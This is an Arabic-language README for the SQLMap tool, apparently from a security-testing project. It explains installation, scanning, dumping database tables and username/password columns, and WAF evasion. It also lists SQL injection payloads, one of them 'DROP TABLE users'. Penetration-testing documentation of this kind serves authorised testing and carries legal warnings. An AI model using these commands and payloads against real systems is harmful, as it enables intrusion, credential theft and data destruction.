# 💉 SQLMap - SQL Injection Detection & Exploitation

## نظرة عامة

**SQLMap** هي أداة مفتوحة المصدر لاكتشاف واستغلال ثغرات SQL Injection.

تُعتبر **الأداة الأقوى** في العالم لفحص ثغرات SQLi.

---

## ✨ المميزات

- ✅ **اكتشاف تلقائي** - لجميع أنواع SQLi
- ✅ **دعم جميع قواعد البيانات** - MySQL, PostgreSQL, MSSQL, Oracle, SQLite, وغيرها
- ✅ **تقنيات متعددة** - Boolean, Time-based, Error-based, UNION, Stacked
- ✅ **استخراج البيانات** - قواعد البيانات، الجداول، الأعمدة، البيانات
- ✅ **تجاوز WAF** - تقنيات متقدمة للتجاوز
- ✅ **دعم Authentication** - Cookies, Headers, Forms

---

## 🚀 التثبيت

### على Kali Linux
```bash
# SQLMap مثبت مسبقاً
sqlmap --version
```

### على Ubuntu/Debian
```bash
sudo apt update
sudo apt install sqlmap -y
```

### من GitHub (الأحدث)
```bash
git clone --depth 1 https://github.com/sqlmapproject/sqlmap.git sqlmap-dev
cd sqlmap-dev
python sqlmap.py --version
```

---

## 📊 الاختبارات المتاحة

### 1. SQL Injection Scan
**الملف:** `sql-injection-scan.js`  
**الوصف:** اكتشاف ثغرات SQL Injection

**الميزات:**
- فحص تلقائي لجميع المعاملات
- اكتشاف نوع قاعدة البيانات
- تحديد التقنيات المستخدمة
- تقرير مفصل

**الاستخدام:**
```bash
# من سطر الأوامر
node sql-injection-scan.js "http://example.com/page?id=1"

# من Dashboard
# اختر "SQLMap: SQL Injection Scanner"
```

---

## 🛠️ الاستخدام الأساسي

### فحص بسيط
```bash
# فحص URL
sqlmap -u "http://example.com/page?id=1"

# فحص مع POST data
sqlmap -u "http://example.com/login" --data="username=admin&password=pass"

# فحص من ملف request
sqlmap -r request.txt
```

### فحص متقدم
```bash
# تحديد المعامل
sqlmap -u "http://example.com/page?id=1&name=test" -p id

# تحديد قاعدة البيانات
sqlmap -u "http://example.com/page?id=1" --dbms=mysql

# تحديد المستوى والخطورة
sqlmap -u "http://example.com/page?id=1" --level=5 --risk=3
```

---

## 📈 أنواع SQL Injection

### 1. Boolean-based Blind
```sql
-- يعتمد على True/False
id=1 AND 1=1  -- True
id=1 AND 1=2  -- False
```

### 2. Time-based Blind
```sql
-- يعتمد على التأخير
id=1 AND SLEEP(5)
```

### 3. Error-based
```sql
-- يعتمد على رسائل الخطأ
id=1 AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(...) FROM information_schema.tables GROUP BY x)a)
```

### 4. UNION Query
```sql
-- استخدام UNION
id=1 UNION SELECT 1,2,3,4
```

### 5. Stacked Queries
```sql
-- تنفيذ استعلامات متعددة
id=1; DROP TABLE users--
```

---

## 🔍 استخراج البيانات

### قواعد البيانات
```bash
# عرض جميع قواعد البيانات
sqlmap -u "http://example.com/page?id=1" --dbs

# عرض قاعدة البيانات الحالية
sqlmap -u "http://example.com/page?id=1" --current-db
```

### الجداول
```bash
# عرض جداول قاعدة بيانات محددة
sqlmap -u "http://example.com/page?id=1" -D database_name --tables
```

### الأعمدة
```bash
# عرض أعمدة جدول محدد
sqlmap -u "http://example.com/page?id=1" -D database_name -T table_name --columns
```

### البيانات
```bash
# استخراج بيانات جدول
sqlmap -u "http://example.com/page?id=1" -D database_name -T table_name --dump

# استخراج أعمدة محددة
sqlmap -u "http://example.com/page?id=1" -D database_name -T users -C username,password --dump
```

---

## 📚 الخيارات المتقدمة

### Authentication
```bash
# استخدام Cookies
sqlmap -u "http://example.com/page?id=1" --cookie="PHPSESSID=abc123"

# استخدام Headers
sqlmap -u "http://example.com/page?id=1" --headers="Authorization: Bearer token123"

# استخدام HTTP Auth
sqlmap -u "http://example.com/page?id=1" --auth-type=Basic --auth-cred="user:pass"
```

### تجاوز WAF
```bash
# استخدام Tamper Scripts
sqlmap -u "http://example.com/page?id=1" --tamper=space2comment

# تأخير بين الطلبات
sqlmap -u "http://example.com/page?id=1" --delay=2

# عشوائية User-Agent
sqlmap -u "http://example.com/page?id=1" --random-agent
```

### المستوى والخطورة
```bash
# Level (1-5): عدد الاختبارات
# Risk (1-3): خطورة الاختبارات

# آمن (افتراضي)
sqlmap -u "http://example.com/page?id=1" --level=1 --risk=1

# شامل (قد يؤثر على قاعدة البيانات)
sqlmap -u "http://example.com/page?id=1" --level=5 --risk=3
```

---

## ⚠️ تحذيرات مهمة

1. ❌ **لا تستخدم على مواقع لا تملكها** - غير قانوني
2. ⚠️ **Risk=3 قد يُدمر البيانات** - استخدم في بيئة الاختبار فقط
3. ⚠️ **قد يُكتشف بواسطة WAF** - استخدم Tamper Scripts
4. ⚠️ **الفحص الشامل بطيء** - قد يستغرق ساعات
5. ✅ **استخدم --batch للوضع التلقائي** - بدون تفاعل

---

## 💡 نصائح

1. **ابدأ بـ --level=1 --risk=1** - آمن وسريع
2. **استخدم --batch** - للتشغيل التلقائي
3. **احفظ النتائج** - `--output-dir=results`
4. **استخدم Tamper Scripts** - لتجاوز WAF
5. **تحقق من النتائج يدوياً** - قد تكون False Positives

---

## 🔗 موارد إضافية

- **الموقع الرسمي:** https://sqlmap.org
- **GitHub:** https://github.com/sqlmapproject/sqlmap
- **الوثائق:** https://github.com/sqlmapproject/sqlmap/wiki
- **Tamper Scripts:** https://github.com/sqlmapproject/sqlmap/tree/master/tamper

---

**✅ جاهز للاستخدام!**

**⚠️ تذكير: استخدم هذه الأداة بمسؤولية وفقط على أنظمة تملك إذناً لاختبارها!**

